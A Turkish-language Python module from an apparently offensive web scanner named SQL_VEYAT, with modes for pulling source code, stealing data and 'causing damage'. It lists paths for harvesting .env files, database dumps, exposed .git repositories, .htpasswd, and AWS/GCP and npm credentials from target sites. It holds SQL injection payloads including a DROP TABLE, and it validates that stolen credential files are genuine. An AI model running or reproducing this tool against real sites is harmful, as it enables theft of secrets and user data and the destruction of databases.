# -*- coding: utf-8 -*-
"""SQL_VEYAT v303 — Detaylı Kaynak Kod Çekme Sistemi
5 mod: Sadece Kaynak Kod | Tüm Dosyalar | Veri Çek | Zarar Ver | .git Derinlemesine

V203 DEĞİŞİKLİKLERİ:
─────────────────────────────────────────────────────────────────────
V203-FIX-1: _indir_ve_dogrula() — domain skoru çok katıydı.
            Uzantısı tanınan dosyalar (php, py, env, sql, zip, json, yaml…)
            format puanı yeterli olduğunda domain skor eşiğini atlar.
            Önceki davranış: domain skoru 0.0 → her şeyi reddediyordu.

V203-FIX-2: _kaydet() — dosya uzantısı `.txt` olarak çıkıyordu çünkü
            `r.content` binary iken unicode hatası kaçırılıyordu.
            Artık orijinal URL yolundaki uzantı korunuyor; sadece uzantısız
            yollar için content-type'a göre doğru uzantı atanıyor.

V203-FIX-3: html_varliklari_cek() — `.txt` ve `.htm` uzantılı bağlantılar
            yanlışlıkla kaynak kod olarak indiriliyordu.
            Artık filtre listesine eklendi: sadece js/css/json/xml/php/py/
            map/conf/yml/yaml geçiyor.

V203-FIX-4: smart_validator SHA-256 cache — yeni hedef açıldığında
            hem core.hash_cache hem smart_validator._sha256_cache temizleniyor.
            Önceden sadece core tarafı temizleniyordu; SV cache dolunca
            her şey DUPLIKAT sayılıp atlanıyordu.

V203-FIX-5: tum_dosyalar_cek() duplikat filtresi — _indir_dogrulamasiz()
            core.icerik_daha_once_goruldu() kullanıyordu ama SV cache'i
            temizlenmediğinden çakışıyordu. Artık iki cache birlikte sıfırlanıyor.

V203-FIX-6: git_derin_cek() — git obje hash'lerini manual URL'e ekleyerek
            pack dosyalarını çekiyordu; hatalı URL formatı nedeniyle hiç
            indirilmiyordu. Format düzeltildi: .pack uzantısı tam yol.

V203-FIX-7: api_kesfet() — /graphql introspect isteği GET yerine POST ile
            Content-Type: application/json gönderiyor; eski GET isteği
            çoğu endpoint'te boş yanıt dönüyordu.

V203-FIX-8: _kaydet() — aynı isimde dosya varsa sayı ekliyor ama uzantı
            kayboluyordu. Düzeltildi: `name + _N + ext` formatı.

V203-FIX-9: zarar_ver() — form action'larını ve input name'lerini bulduktan
            sonra bunları payload ile de test ediyor (sadece /?id= değil).
            Form fuzzing gerçekten çalışır hale getirildi.

V203-FIX-10: Yeni EKSTRA YOLLAR listesi eklendi (modern framework/cloud):
             .github/workflows/, docker-compose.yml, k8s manifest, terraform,
             .npmrc, .yarnrc, .cargo/credentials, AWS config, GCP, Helm.
─────────────────────────────────────────────────────────────────────
"""
import os, re, time, urllib.parse
import core
import config as CFG
import smart_validator as SV

R  = "\033[91m"; G = "\033[92m"; Y = "\033[93m"
C  = "\033[96m"; M = "\033[95m"; W = "\033[0m"

DOMAINDEN_GELMELI = True

KAYNAK_YOLLARI_GENISLETILMIS = [
    # ═══════════════════════ 1. KÖK DİZİN ═══════════════════════
    "/README.md", "/LICENSE", "/CHANGELOG.md", "/CONTRIBUTING.md",
    "/SECURITY.md", "/CODE_OF_CONDUCT.md", "/CODEOWNERS",
    "/.gitignore", "/.gitattributes", "/.editorconfig", "/.nvmrc",
    "/.env", "/.env.example", "/.env.production", "/.env.local",
    "/.env.dev", "/.env.development", "/.env.staging", "/.env.backup",
    "/.env.test", "/.env.prod", "/.env.development.local",
    # Paket/bağımlılık (kök)
    "/package.json", "/package-lock.json", "/yarn.lock", "/pnpm-lock.yaml",
    "/requirements.txt", "/pyproject.toml", "/setup.py", "/setup.cfg",
    "/composer.json", "/composer.lock",
    "/Cargo.toml", "/Cargo.lock", "/go.mod", "/go.sum", "/pom.xml",
    "/Gemfile", "/Gemfile.lock", "/Pipfile", "/Pipfile.lock",
    # ═══════════════════════ 2. DERLEME & YAPILANDIRMA ═══════════════════════
    "/vite.config.js", "/vite.config.ts", "/vite.config.mjs",
    "/webpack.config.js", "/webpack.config.ts",
    "/next.config.js", "/next.config.mjs", "/next.config.ts",
    "/nuxt.config.ts", "/nuxt.config.js", "/astro.config.mjs",
    "/tsconfig.json", "/tsconfig.base.json", "/jsconfig.json",
    "/babel.config.js", "/babel.config.json", "/postcss.config.js",
    "/tailwind.config.js", "/tailwind.config.ts",
    "/.eslintrc", "/.eslintrc.js", "/.eslintrc.json", "/.eslintrc.yml",
    "/.prettierrc", "/.prettierrc.js", "/.prettierrc.json",
    "/.stylelintrc", "/.stylelintrc.json", "/.browserslistrc",
    "/.babelrc", "/.babelrc.js", "/.babelrc.json",
    # Ortam/config
    "/config.php", "/wp-config.php", "/configuration.php",
    "/config.py", "/settings.py", "/config.yaml", "/config.yml",
    "/config.ini", "/config.json", "/app/config.php",
    "/web.config", "/appsettings.json", "/appsettings.Development.json",
    "/application.yml", "/application.properties",
    # ═══════════════════════ 3. ÖN YÜZ (FRONTEND) ═══════════════════════
    "/index.html", "/main.js", "/main.ts", "/main.tsx", "/main.jsx",
    "/index.ts", "/index.tsx", "/index.js", "/index.jsx",
    "/App.vue", "/App.jsx", "/App.tsx", "/app.vue", "/app.jsx", "/app.tsx",
    "/main.vue", "/main.tsx", "/main.jsx",
    "/router/index.js", "/router/index.ts", "/router.js", "/router.ts",
    "/routes/index.js", "/routes/index.ts",
    "/store/index.js", "/store/index.ts", "/store.js", "/store.ts",
    "/store/modules/auth.js", "/store/modules/user.js",
    "/hooks/index.js", "/hooks/index.ts", "/hooks/useAuth.js",
    "/context/AuthContext.js", "/context/index.js",
    "/services/index.js", "/services/index.ts", "/services/api.js",
    "/services/api.ts", "/api/index.js", "/api/index.ts",
    "/utils/index.js", "/utils/index.ts", "/utils.js", "/utils.ts",
    "/constants/index.js", "/constants/index.ts", "/constants.js",
    "/types/index.d.ts", "/types/index.ts", "/types.ts",
    "/i18n/index.js", "/i18n/index.ts", "/locales/index.json",
    "/locales/tr.json", "/locales/en.json", "/locales/de.json",
    "/styles/index.css", "/styles/main.css", "/styles/app.css",
    "/styles/index.scss", "/styles/main.scss", "/styles/app.scss",
    "/assets/index.js", "/assets/index.ts",
    # ═══════════════════════ 4. GENEL (PUBLIC) DOSYALAR ═══════════════════════
    "/favicon.ico", "/manifest.json", "/service-worker.js",
    "/robots.txt", "/sitemap.xml", "/ads.txt",
    "/.well-known/security.txt", "/security.txt",
    "/404.html", "/500.html", "/error.html",
    "/opengraph-image.png", "/og-image.png",
    # ═══════════════════════ 5. ARKA YÜZ (BACKEND) ═══════════════════════
    "/server.js", "/server.ts", "/app.js", "/app.ts",
    "/main.py", "/manage.py", "/index.php", "/main.go",
    "/main.rb", "/main.rs", "/main.java", "/Program.cs",
    "/routes/index.js", "/routes/index.ts", "/routes/api.js",
    "/controllers/index.js", "/controllers/index.ts",
    "/models/index.js", "/models/index.ts",
    "/services/index.js", "/services/index.ts",
    "/repositories/index.js", "/repositories/index.ts",
    "/middlewares/index.js", "/middlewares/index.ts",
    "/middleware/auth.js", "/middleware/auth.ts",
    "/middleware/rateLimit.js", "/middleware/rateLimit.ts",
    "/middleware/cors.js", "/middleware/cors.ts",
    "/validators/index.js", "/validators/index.ts",
    "/config/index.js", "/config/index.ts", "/config/database.js",
    "/jobs/index.js", "/jobs/index.ts", "/queues/index.js",
    "/events/index.js", "/events/index.ts",
    "/mail/templates/index.html", "/email/templates/index.html",
    "/views/index.html", "/templates/index.html",
    "/uploads/", "/storage/", "/logs/",
    # ═══════════════════════ 6. VERİTABANI ═══════════════════════
    "/migrations/", "/seeds/", "/seed/",
    "/schema.sql", "/prisma/schema.prisma", "/prisma/migrations/",
    "/docker-compose.yml", "/docker-compose.prod.yml",
    "/backup.sql", "/database.sql", "/db.sql", "/dump.sql",
    "/backup.zip", "/backup.tar.gz", "/site.zip", "/www.zip",
    "/html.zip", "/web.zip", "/old.zip", "/dev.zip", "/kaynak.zip",
    "/htdocs.zip", "/public_html.zip",
    # ═══════════════════════ 7. API DOKÜMANTASYONU ═══════════════════════
    "/openapi.yaml", "/openapi.yml", "/openapi.json",
    "/swagger.json", "/swagger.yaml", "/swagger-ui.html",
    "/api/swagger.json", "/api/v1/swagger.json", "/api/v2/swagger.json",
    "/api/docs", "/api/documentation",
    "/postman_collection.json", "/collection.json",
    "/graphql", "/graphql/introspect", "/schema.graphql",
    # ═══════════════════════ 8. TEST ═══════════════════════
    "/tests/", "/__tests__/", "/test/",
    "/jest.config.js", "/jest.config.ts", "/vitest.config.ts",
    "/cypress/", "/playwright.config.ts", "/playwright.config.js",
    "/mocks/", "/fixtures/", "/coverage/",
    # ═══════════════════════ 9. DEVOPS & CI/CD ═══════════════════════
    "/Dockerfile", "/Dockerfile.prod", "/.dockerignore",
    "/.github/workflows/deploy.yml", "/.github/workflows/ci.yml",
    "/.github/workflows/build.yml", "/.github/workflows/test.yml",
    "/.gitlab-ci.yml", "/Jenkinsfile", "/.circleci/config.yml",
    "/k8s/", "/kubernetes/deployment.yaml", "/k8s/deployment.yaml",
    "/helm/", "/charts/",
    "/terraform/main.tf", "/main.tf", "/variables.tf", "/outputs.tf",
    "/ansible/", "/playbook.yml",
    "/nginx.conf", "/.htaccess", "/vercel.json", "/netlify.toml",
    "/Procfile", "/.husky/", "/commitlint.config.js",
    "/dependabot.yml", "/renovate.json",
    "/ISSUE_TEMPLATE/", "/PULL_REQUEST_TEMPLATE.md",
    "/Makefile", "/build.gradle", "/settings.gradle",
    "/apache2.conf", "/httpd.conf", "/supervisord.conf",
    "/gunicorn.conf.py", "/uwsgi.ini",
    # ═══════════════════════ 10. İÇERİK & EK ARAÇLAR ═══════════════════════
    "/content/", "/posts/", "/docs/", "/.storybook/",
    "/sentry.config.js", "/sentry.config.ts",
    "/analytics.json", "/ga_config.js",
    # ═══════════════════════ KAYNAK KONTROL ═══════════════════════
    "/.git/config", "/.git/HEAD", "/.git/index", "/.git/packed-refs",
    "/.git/COMMIT_EDITMSG", "/.git/refs/heads/master", "/.git/refs/heads/main",
    "/.git/refs/heads/develop", "/.git/refs/heads/dev",
    "/.git/logs/HEAD", "/.git/logs/refs/heads/master",
    "/.svn/entries", "/.svn/wc.db",
    # ═══════════════════════ ERİŞİM KONTROLÜ ═══════════════════════
    "/.htaccess", "/.htpasswd", "/.DS_Store",
    # ═══════════════════════ FRAMEWORK/CMS ═══════════════════════
    "/phpinfo.php", "/info.php", "/test.php", "/debug.php",
    "/wp-login.php", "/wp-admin", "/xmlrpc.php", "/readme.html",
    "/administrator/index.php", "/admin/index.php",
    "/joomla.xml", "/admin/", "/panel/", "/dashboard/", "/cpanel/",
    "/phpmyadmin/", "/adminer.php", "/adminer/",
    "/db/", "/database/", "/mysql/", "/sql/",
    # ═══════════════════════ MODERN CLOUD/DEVOPS ═══════════════════════
    "/.npmrc", "/.yarnrc", "/.yarnrc.yml",
    "/.aws/credentials", "/.aws/config",
    "/gcp-credentials.json", "/service-account.json",
    "/helm/values.yaml", "/charts/values.yaml",
    "/.travis.yml", "/.circleci/config.yml",
    # ═══════════════════════ KULLANICI VERİLERİ ═══════════════════════
    "/users.csv", "/emails.txt", "/passwords.txt",
    "/export.csv", "/data.json", "/users.json",
    # ═══════════════════════ DİĞER ═══════════════════════
    "/VERSION", "/server-status", "/server-info",
    "/uploads/", "/images/", "/assets/", "/static/", "/media/",
    "/files/", "/downloads/", "/content/",
    "/error.log", "/access.log", "/debug.log", "/app.log",
    "/storage/logs/laravel.log", "/var/log/apache2/error.log",
    "/web.xml", "/WEB-INF/web.xml", "/META-INF/MANIFEST.MF",
]

TUM_DOSYALAR_YOLLARI = KAYNAK_YOLLARI_GENISLETILMIS + [
    # V1.600.0: Ekstra derin klasör taramaları
    "/components/", "/pages/", "/views/", "/layouts/",
    "/store/modules/", "/hooks/", "/context/",
    "/middleware/", "/routes/", "/controllers/", "/models/",
    "/services/", "/repositories/", "/validators/",
    "/jobs/", "/queues/", "/events/", "/mail/",
    "/migrations/", "/seeds/", "/seed/",
    "/tests/", "/__tests__/", "/test/",
    "/cypress/", "/playwright/",
    "/k8s/", "/kubernetes/", "/helm/", "/charts/",
    "/terraform/", "/ansible/",
    "/content/", "/posts/", "/docs/", "/.storybook/",
    "/mocks/", "/fixtures/", "/coverage/",
    "/uploads/", "/storage/", "/logs/",
    "/node_modules/.package-lock.json",
    "/vendor/composer/installed.json",
]

ZARAR_SQL_PAYLOADS = [
    "' OR '1'='1",
    "' OR 1=1--",
    "' UNION SELECT NULL--",
    "'; DROP TABLE users--",
    "' AND SLEEP(5)--",
    "1' ORDER BY 1--",
    "1' ORDER BY 100--",
    "' UNION SELECT table_name FROM information_schema.tables--",
    "admin'--",
    "1 OR 1=1",
    "' OR 'x'='x",
]

VERI_CEKME_YOLLARI = [
    # V1.600.0: Genişletilmiş veri çekme listesi
    "/.env", "/.env.local", "/.env.production", "/.env.example",
    "/.env.dev", "/.env.development", "/.env.staging", "/.env.backup",
    "/.env.test", "/.env.prod", "/.env.development.local",
    "/wp-config.php", "/config.php", "/configuration.php",
    "/config.py", "/settings.py", "/config.yaml", "/config.yml",
    "/config.ini", "/config.json", "/app/config.php",
    "/appsettings.json", "/appsettings.Development.json",
    "/application.yml", "/application.properties",
    "/backup.sql", "/database.sql", "/db.sql", "/dump.sql",
    "/backup.zip", "/backup.tar.gz", "/site.zip", "/www.zip",
    "/.htpasswd", "/.htaccess",
    "/composer.json", "/package.json", "/package-lock.json",
    "/yarn.lock", "/pnpm-lock.yaml", "/requirements.txt",
    "/users.json", "/users.csv", "/emails.txt", "/passwords.txt",
    "/export.csv", "/data.json",
    "/.aws/credentials", "/.aws/config",
    "/gcp-credentials.json", "/service-account.json",
    "/.npmrc", "/.yarnrc", "/.yarnrc.yml",
    "/prisma/schema.prisma", "/schema.sql",
    "/docker-compose.yml", "/docker-compose.prod.yml",
    "/.github/workflows/deploy.yml", "/.github/workflows/ci.yml",
    "/.git/config", "/.git/HEAD", "/.git/packed-refs",
    "/.git/COMMIT_EDITMSG", "/.git/logs/HEAD",
]

# V1.600.0: Genişletilmiş Uzantı → Content-Type eşlemesi (kaydetme için)
UZANTI_CT_MAP = {
    "php":  "application/x-php",
    "py":   "text/x-python",
    "js":   "application/javascript",
    "jsx":  "application/javascript",
    "ts":   "application/typescript",
    "tsx":  "application/typescript",
    "vue":  "text/html",
    "svelte": "text/html",
    "rb":   "text/x-ruby",
    "go":   "text/x-go",
    "rs":   "text/x-rust",
    "java": "text/x-java",
    "cs":   "text/x-csharp",
    "json": "application/json",
    "yaml": "text/yaml",
    "yml":  "text/yaml",
    "xml":  "application/xml",
    "sql":  "application/sql",
    "env":  "text/plain",
    "conf": "text/plain",
    "ini":  "text/plain",
    "cfg":  "text/plain",
    "properties": "text/plain",
    "sh":   "text/x-shellscript",
    "txt":  "text/plain",
    "md":   "text/markdown",
    "toml": "text/toml",
    "tf":   "text/plain",
    "zip":  "application/zip",
    "gz":   "application/gzip",
    "html": "text/html",
    "htm":  "text/html",
    "css":  "text/css",
    "scss": "text/x-scss",
    "sass": "text/x-sass",
    "less": "text/x-less",
    "map":  "application/json",
    "graphql": "application/graphql",
    "prisma": "text/plain",
    "gradle": "text/plain",
    "lock": "text/plain",
}


def _cdn_tespiti(response_headers):
    """CDN tespitini HTTP başlıklarından yap."""
    if not response_headers:
        return False, ""
    h = {k.lower(): v.lower() for k, v in response_headers.items()}
    if "cf-ray" in h or "x-cf-ray" in h:
        return True, "Cloudflare (CF-RAY header)"
    srv = h.get("server", "")
    if "cloudflare" in srv:
        return True, f"Cloudflare (Server: {srv})"
    if "x-cache" in h and "cloudfront" in h.get("x-cache", ""):
        return True, "CloudFront CDN"
    if "x-served-by" in h and "fastly" in h.get("x-served-by", ""):
        return True, "Fastly CDN"
    return False, ""


def _domain_dogrula(icerik_bytes, host, url_yolu, content_type="", response_headers=None):
    """V203: Gelişmiş domain doğrulama.
    FIX-A: HTML hata sayfası tespiti EN ÖNCE yapılıyor (JSON/YAML/Python kontrolünden önce).
    FIX-B: .github/ yolları artık .git bloğuna girmiyor — YAML olarak işleniyor.
    FIX-C: YAML kontrolü HTML içeriğinde de ':' geçtiği için yanlış ret yapıyordu — önce HTML filtresi.
    FIX-D: 'Python syntax yok' mesajı yerine gerçek sebep gösteriliyor.
    FIX-E: Gizli dosyalar (.htaccess, .env, credentials) için içerik skoru düşürüldü.
    """
    if not icerik_bytes:
        return False, 0.0, "boş içerik"

    icerik = icerik_bytes[:8000].decode("utf-8", errors="ignore").lower()
    host_lower = host.lower()
    domain_parcalari = host_lower.split(".")
    tld = domain_parcalari[-1] if domain_parcalari else ""
    sld = domain_parcalari[-2] if len(domain_parcalari) > 1 else ""
    ana_domain = f"{sld}.{tld}" if sld else host_lower

    skor = 0.0
    kanitlar = []

    # CDN tespiti
    _cdn_arkasinda, _cdn_tur = _cdn_tespiti(response_headers or {})
    if _cdn_arkasinda:
        kanitlar.append(f"CDN: {_cdn_tur}")
        skor += 0.1

    # ── FIX-A: HTML hata sayfası tespiti EN ÖNCE ──────────────────
    # JSON/YAML/Python kontrolünden ÖNCE gelmeli — aksi halde
    # Cloudflare 404 HTML'i "geçersiz JSON" veya "YAML formatı yok" olarak raporlanıyor.
    _icerik_bas = icerik[:500]
    _html_mi = ("<!doctype html" in _icerik_bas or
                "<html" in _icerik_bas or
                ("<head" in _icerik_bas and "<body" in icerik[:2000]))

    hata_isaretleri = [
        "404 not found", "page not found", "file not found",
        "not found", "error 404", "404 error",
        "access denied", "403 forbidden", "not exist",
        "bir hata oluştu", "sayfa bulunamadı", "url kullanılamıyor",
        "the requested url", "object not found",
        "this site can't be reached", "err_connection_refused",
    ]
    for hata in hata_isaretleri:
        if hata in icerik[:2000]:
            return False, 0.0, f"sunucu 404/403 HTML döndürdü ({hata})"

    yol = url_yolu.lower()

    # Kaynak beklenen yollarda HTML geldi → direkt red
    _kaynak_uzantilari = (".php", ".py", ".env", ".sql", ".zip", ".yaml",
                          ".yml", ".json", ".ini", ".conf", ".cfg", ".tf",
                          ".toml", ".sh", ".npmrc", ".htaccess", ".htpasswd")
    _kaynak_parcalari  = ("/.git/", "/.svn/", "/.env", "/.htaccess",
                          "/.htpasswd", "/.aws/", "/config", "/wp-config",
                          "/settings", "/.github/", "/credentials")
    _yol_kaynak = (yol.endswith(_kaynak_uzantilari) or
                   any(p in yol for p in _kaynak_parcalari))

    if _html_mi and _yol_kaynak:
        return False, 0.0, f"HTML hata sayfası döndü — dosya sunucuda yok ({url_yolu})"

    # Domain adı içerikte mi?
    if ana_domain in icerik:
        skor += 0.3
        kanitlar.append(f"domain içerikte: {ana_domain}")
    if host_lower in icerik:
        skor += 0.2
        kanitlar.append(f"host içerikte: {host_lower}")

    # ── FIX-B: .github/ yolları .git bloğuna GİRMESİN ────────────
    # .github/workflows/*.yml → YAML formatında kontrol et
    if "/.github/" in yol:
        if ":" in icerik[:300] and not _html_mi:
            FORMAT_PUAN = 0.7; FORMAT_NEDEN = "GitHub Actions YAML"
            kanitlar.append(FORMAT_NEDEN)
            return True, min(1.0, FORMAT_PUAN + skor * 0.3), ", ".join(kanitlar)
        else:
            return False, 0.0, f"GitHub Actions dosyası bulunamadı ({url_yolu})"

    # ── Format tabanlı doğrulama ───────────────────────────────────
    FORMAT_PUAN = 0.0
    FORMAT_NEDEN = ""

    if "/.git/" in yol:
        # Sadece gerçek .git/ dizini — .github/ buraya girmez (FIX-B)
        if "[core]" in icerik or "ref:" in icerik or "commit" in icerik or "pack-refs" in icerik:
            FORMAT_PUAN = 0.9; FORMAT_NEDEN = "git format"
        else:
            return False, 0.0, "git formatı değil (dosya sunucuda kapalı)"

    elif yol.endswith(".env") or "/.env" in yol:
        if "=" in icerik[:500]:
            FORMAT_PUAN = 0.85; FORMAT_NEDEN = ".env KEY=VALUE"
        else:
            return False, 0.0, ".env bulunamadı (sunucu 404 döndürdü)"

    elif ".php" in yol or "wp-config" in yol:
        if "<?php" in icerik or "<?" in icerik[:100]:
            FORMAT_PUAN = 0.8; FORMAT_NEDEN = "PHP dosyası"
        else:
            return False, 0.0, "PHP dosyası sunucuda yok veya erişim kapalı"

    elif yol.endswith(".sql") or "dump.sql" in yol:
        sql_kw = ["create table", "insert into", "drop table",
                  "select ", "update ", "database", "charset"]
        if any(k in icerik for k in sql_kw):
            FORMAT_PUAN = 0.85; FORMAT_NEDEN = "SQL dump"
        else:
            return False, 0.0, "SQL dosyası sunucuda yok"

    elif yol.endswith(".zip") or yol.endswith(".tar.gz"):
        if icerik_bytes[:2] == b"PK" or icerik_bytes[:2] == b"\x1f\x8b":
            FORMAT_PUAN = 0.9; FORMAT_NEDEN = "binary arşiv"
        else:
            return False, 0.0, "ZIP/GZ sunucuda yok"

    elif yol.endswith("robots.txt"):
        if "user-agent" in icerik or "disallow" in icerik:
            FORMAT_PUAN = 0.7; FORMAT_NEDEN = "robots.txt"
        else:
            return False, 0.0, "robots.txt yok"

    elif yol.endswith("sitemap.xml"):
        if "<urlset" in icerik or "<sitemapindex" in icerik or "<?xml" in icerik:
            FORMAT_PUAN = 0.7; FORMAT_NEDEN = "sitemap"
        else:
            return False, 0.0, "sitemap yok"

    elif yol.endswith(".json"):
        # FIX-A: HTML zaten üstte reddedildi, burada sadece gerçek JSON kontrol et
        import json as _json
        try:
            _json.loads(icerik_bytes[:5000].decode("utf-8", errors="ignore"))
            FORMAT_PUAN = 0.65; FORMAT_NEDEN = "JSON"
        except Exception:
            return False, 0.0, "JSON dosyası sunucuda yok (404 HTML döndü)"

    elif yol.endswith(".py"):
        # FIX-D: Gerçek sebep — dosya yok mu, Python değil mi?
        if _html_mi:
            return False, 0.0, "Python dosyası sunucuda yok (404 HTML döndü)"
        if any(k in icerik for k in ["def ", "import ", "class ", "from "]):
            FORMAT_PUAN = 0.75; FORMAT_NEDEN = "Python"
        else:
            return False, 0.0, "Python syntax bulunamadı"

    elif yol.endswith((".yml", ".yaml")):
        # FIX-C: YAML kontrolünden önce HTML tespiti (üstte zaten yapıldı ama
        # burada da ek kontrol — Cloudflare HTML içinde ':' geçiyor)
        if _html_mi:
            return False, 0.0, "YAML dosyası sunucuda yok (404 HTML döndü)"
        if ":" in icerik[:300]:
            FORMAT_PUAN = 0.65; FORMAT_NEDEN = "YAML"
        else:
            return False, 0.0, "YAML formatı bulunamadı"

    elif yol.endswith(".tf") or "terraform" in yol:
        if _html_mi:
            return False, 0.0, "Terraform dosyası sunucuda yok"
        if "resource" in icerik or "variable" in icerik or "provider" in icerik:
            FORMAT_PUAN = 0.7; FORMAT_NEDEN = "Terraform"

    elif yol.endswith(".sh"):
        if _html_mi:
            return False, 0.0, "Shell script sunucuda yok"
        if "#!/" in icerik or "bash" in icerik:
            FORMAT_PUAN = 0.7; FORMAT_NEDEN = "Shell script"

    elif yol.endswith(".toml"):
        if _html_mi:
            return False, 0.0, "TOML dosyası sunucuda yok"
        if "[" in icerik and "=" in icerik:
            FORMAT_PUAN = 0.65; FORMAT_NEDEN = "TOML"

    elif ".npmrc" in yol or ".yarnrc" in yol:
        if _html_mi:
            return False, 0.0, ".npmrc/.yarnrc sunucuda yok"
        if "registry" in icerik or "=" in icerik:
            FORMAT_PUAN = 0.7; FORMAT_NEDEN = ".npmrc"

    elif ".htaccess" in yol or ".htpasswd" in yol:
        if _html_mi:
            return False, 0.0, ".htaccess/.htpasswd sunucuda yok veya erişim kapalı"
        if "rewriterule" in icerik or "options" in icerik or ":" in icerik[:200]:
            FORMAT_PUAN = 0.8; FORMAT_NEDEN = ".htaccess/passwd"

    elif "credentials" in yol or ".aws/" in yol:
        if _html_mi:
            return False, 0.0, "Credentials dosyası sunucuda yok"
        if "aws_access_key" in icerik or "aws_secret" in icerik or "[default]" in icerik:
            FORMAT_PUAN = 0.95; FORMAT_NEDEN = "AWS credentials"

    # FIX-E: Format skoru yeterliyse kabul et
    if FORMAT_PUAN >= 0.65:
        skor_toplam = FORMAT_PUAN
        if skor > 0:
            skor_toplam = min(1.0, FORMAT_PUAN + skor * 0.3)
        kanitlar.append(FORMAT_NEDEN)
        return True, skor_toplam, ", ".join(kanitlar)

    # Format tanınmadı — domain skoru yeterli mi?
    if skor >= 0.3 and len(icerik_bytes) > 100 and not _html_mi:
        kanitlar.append("domain kanıtı yeterli")
        return True, skor, ", ".join(kanitlar)

    if len(icerik_bytes) < 50:
        return False, 0.0, f"çok küçük yanıt ({len(icerik_bytes)} byte)"

    if len(icerik_bytes) > 100 and not _html_mi:
        skor += 0.3
        kanitlar.append("içerik mevcut")

    sonuc = skor >= 0.3
    return sonuc, min(1.0, skor), ", ".join(kanitlar) if kanitlar else "genel içerik"


def _uzanti_tahmin(yol, content_type=""):
    """V203-FIX-2: URL yolundan veya Content-Type'dan doğru uzantı belirle."""
    # Önce URL yolundaki uzantıya bak
    _, ext = os.path.splitext(yol)
    ext = ext.lower().lstrip(".")
    if ext and ext in UZANTI_CT_MAP:
        return ext

    # URL yolunda uzantı yok — Content-Type'dan tahmin et
    ct = content_type.lower()
    if "php" in ct:         return "php"
    if "python" in ct:      return "py"
    if "javascript" in ct:  return "js"
    if "json" in ct:        return "json"
    if "yaml" in ct:        return "yaml"
    if "xml" in ct:         return "xml"
    if "sql" in ct:         return "sql"
    if "zip" in ct:         return "zip"
    if "gzip" in ct:        return "gz"
    if "shell" in ct:       return "sh"
    if "plain" in ct:       return "txt"
    if "html" in ct:        return "html"

    # Yol adından tahmin et
    yol_lower = yol.lower()
    if ".env" in yol_lower:                         return "env"
    if "config" in yol_lower:                       return "conf"
    if "makefile" in yol_lower:                     return "mk"
    if "dockerfile" in yol_lower:                   return "dockerfile"
    if "gemfile" in yol_lower:                      return "rb"
    if "pipfile" in yol_lower:                      return "toml"
    if "cargo" in yol_lower:                        return "toml"
    if "terraform" in yol_lower or yol_lower.endswith(".tf"): return "tf"
    if ".git/" in yol_lower:                        return "git"

    return "bin"  # Bilinmeyen — binary


class DetayliKaynakCekici:
    """V203: Domain-filtrelenmiş, çok modlu kaynak/veri/saldırı sistemi."""

    def __init__(self, parsed, out_dir, durum=None):
        self.parsed   = parsed
        self.out_dir  = out_dir
        self.durum    = durum
        self.host     = parsed.netloc.split(":")[0]
        self.base     = f"{parsed.scheme}://{parsed.netloc}"
        self.htt      = core.Htt(self.base)
        self.kod_dir  = os.path.join(out_dir, "detay_kaynak")
        os.makedirs(self.kod_dir, exist_ok=True)
        self.bulunan  = {}
        self.hatali   = []
        self.indirilen = []
        # V203-FIX-4: Her iki cache'i birden temizle
        core.hash_cache_sifirla()
        SV.sha256_cache_sifirla()

    def _log(self, tag, metin):
        core.log(metin)
        if self.durum:
            self.durum.log(tag, metin)

    def _indir_ve_dogrula(self, yol):
        r = self.htt.get(yol)
        if not r:
            return False, None, "bağlantı hatası"
        if r.status_code != 200:
            return False, None, f"HTTP {r.status_code}"
        ct = r.headers.get("Content-Type", "")

        if DOMAINDEN_GELMELI:
            gecerli, skor, neden = _domain_dogrula(
                r.content, self.host, yol, ct,
                response_headers=dict(r.headers)
            )
            if not gecerli:
                self.hatali.append((yol, neden))
                return False, None, neden
        else:
            skor = 1.0
            neden = "domain doğrulaması devre dışı"

        # V203-FIX-4: SV cache temiz — duplikat sorun yok
        sv_sonuc = SV.dogrula(r, yol)
        if sv_sonuc['sonuc'] in (SV.YANLIS, SV.DUPLIKAT):
            self.hatali.append((yol, sv_sonuc['neden']))
            return False, None, sv_sonuc['neden']

        return True, r, f"skor:{skor:.0%} — {neden} [SV:{sv_sonuc['sonuc']}]"

    def _indir_dogrulamasiz(self, yol):
        """Doğrulama olmadan doğrudan indir — TÜM DOSYALAR modu."""
        r = self.htt.get(yol)
        if not r:
            return False, None, "bağlantı hatası"
        if r.status_code != 200:
            return False, None, f"HTTP {r.status_code}"
        if len(r.content) < 10:
            return False, None, "boş yanıt"
        if core.icerik_daha_once_goruldu(r.content):
            return False, None, "duplikat içerik — atlandı"
        return True, r, f"{len(r.content)} byte"

    def _kaydet(self, yol, icerik, content_type=""):
        """V203-FIX-2 + FIX-8: Uzantıyı koru, dosya adı çakışmasında uzantı kaybolmasın."""
        safe = re.sub(r"[^A-Za-z0-9._-]", "_", yol.lstrip("/"))

        # Uzantı yoksa veya "txt" ise doğru uzantıyı belirle
        _, ext = os.path.splitext(safe)
        gercek_uzanti = _uzanti_tahmin(yol, content_type)

        if not ext or ext.lower() == ".txt" and gercek_uzanti != "txt":
            safe = safe.rstrip("_") + "." + gercek_uzanti
        elif not ext:
            safe = safe + "." + gercek_uzanti

        # V2.100.0-FIX: Windows'ta dosya adı 255 karakteri aşamaz (WinError 206).
        # Uzun URL yolları kırpılır; uzantı korunur.
        if len(safe) > 180:
            kok, son_ek = os.path.splitext(safe)
            safe = kok[:180 - len(son_ek)] + son_ek

        fp = os.path.join(self.kod_dir, safe)

        # V203-FIX-8: Çakışma durumunda uzantıyı koru
        if os.path.exists(fp):
            base_name, base_ext = os.path.splitext(fp)
            i = 1
            while os.path.exists(fp):
                fp = f"{base_name}_{i}{base_ext}"
                i += 1

        with open(fp, "wb") as f:
            f.write(icerik)
        self.indirilen.append(fp)
        return fp

    def git_derin_cek(self):
        """V203: .git deposundan tam kaynak kodu çek."""
        self._log("KOD", ".git depo tam çekimi başlıyor...")
        git_dosyalar = [
            "/.git/config", "/.git/HEAD", "/.git/packed-refs",
            "/.git/index", "/.git/COMMIT_EDITMSG",
            "/.git/refs/heads/master", "/.git/refs/heads/main",
            "/.git/refs/heads/develop",
            "/.git/info/refs", "/.git/info/packs",
            "/.git/objects/info/packs",
            "/.git/logs/HEAD",
        ]
        git_dir = os.path.join(self.kod_dir, ".git")
        os.makedirs(git_dir, exist_ok=True)

        for gp in git_dosyalar:
            gecerli, r, neden = self._indir_ve_dogrula(gp)
            if gecerli and r:
                fn = gp.lstrip("/").replace("/", "_")
                fp = os.path.join(git_dir, fn)
                with open(fp, "wb") as f:
                    f.write(r.content)
